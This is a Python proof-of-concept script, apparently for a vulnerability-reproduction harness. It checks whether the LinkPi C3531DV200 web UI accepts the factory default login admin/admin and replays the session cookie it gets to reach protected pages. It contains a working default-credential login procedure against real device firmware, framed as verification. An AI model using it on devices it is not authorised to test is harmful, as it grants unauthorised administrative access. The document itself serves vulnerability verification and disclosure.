#!/usr/bin/env python3
"""VULN-default-admin-creds - LinkPi C3531DV200 web UI ships a factory default
administrator credential (admin / admin) and accepts it unauthenticated.

/link/config/passwd.json in firmware build 20260930 contains
    [{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"}, ...]
where 21232f297a57a5a743894a0e4a801fc3 = md5("admin").  POST /link/action.php
(Link\\Ctx\\Login::onLogin) grants a PHP session with $_SESSION['login']=admin on
that hash, which unlocks every session-protected page (link/session.php).

Steps (all through the nginx front-end, port 80):
  1. control: GET /dashboard.php (no cookie) -> 302 /login.php
  2. control: POST /link/action.php admin / wrongpass -> 302 /login.php?u=e and
     the issued session still gets 302 on /dashboard.php
  3. trigger: POST /link/action.php admin / admin -> 302 /dashboard.php + Set-Cookie
  4. replay: GET /dashboard.php and GET /sys.php with that cookie -> 200

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def get_cookie(hdrs):
    """Return the PHPSESSID cookie value from a Set-Cookie header (or '')."""
    sc = hdrs.get("Set-Cookie") or hdrs.get("set-cookie") or ""
    m = re.search(r"PHPSESSID=([^;]+)", sc)
    return m.group(1) if m else ""


def login(base, username, password):
    body = urllib.parse.urlencode({"username": username, "password": password}).encode("utf-8")
    return http_request(base + "/link/action.php", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. control: unauthenticated dashboard is redirected to login
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php without session -> 302 /login.php",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: wrong password is rejected and its session stays unauthenticated
    st, hdrs, body = login(base, "admin", "wrongpass-control")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    bad_cookie = get_cookie(hdrs)
    st2 = 0
    if bad_cookie:
        st2, _h, _b = http_request(base + "/dashboard.php", headers={"Cookie": "PHPSESSID=" + bad_cookie})
    checks.add("control: wrong password -> login.php?u=e and cookie is not authenticated",
               st in (301, 302, 303, 307) and "u=e" in loc and st2 in (301, 302, 303, 307),
               "login HTTP %s Location=%r; dashboard with bad cookie HTTP %s" % (st, loc, st2))

    # 3. trigger: factory default credential admin/admin
    st, hdrs, body = login(base, "admin", "admin")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    cookie = get_cookie(hdrs)
    checks.add("trigger: POST /link/action.php admin/admin redirects to /dashboard.php with a session",
               st in (301, 302, 303, 307) and "dashboard.php" in loc and bool(cookie),
               "HTTP %s Location=%r Set-Cookie=%r" % (st, loc, cookie))

    # 4. replay: the issued session unlocks session-protected pages
    st, hdrs, body = http_request(base + "/dashboard.php", headers={"Cookie": "PHPSESSID=" + cookie})
    checks.add("replay: GET /dashboard.php with the default-cred session -> 200",
               st == 200 and "LinkPi" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))
    st2, hdrs2, body2 = http_request(base + "/sys.php", headers={"Cookie": "PHPSESSID=" + cookie})
    checks.add("replay: GET /sys.php (session-protected page) -> 200",
               st2 == 200 and "LinkPi" in body2, "HTTP %s body[:80]=%r" % (st2, body2[:80]))
    if st == 200 and st2 == 200:
        evidence_parts.append("admin/admin session -> /dashboard.php 200, /sys.php 200")

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "default credential admin/admin authenticates")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
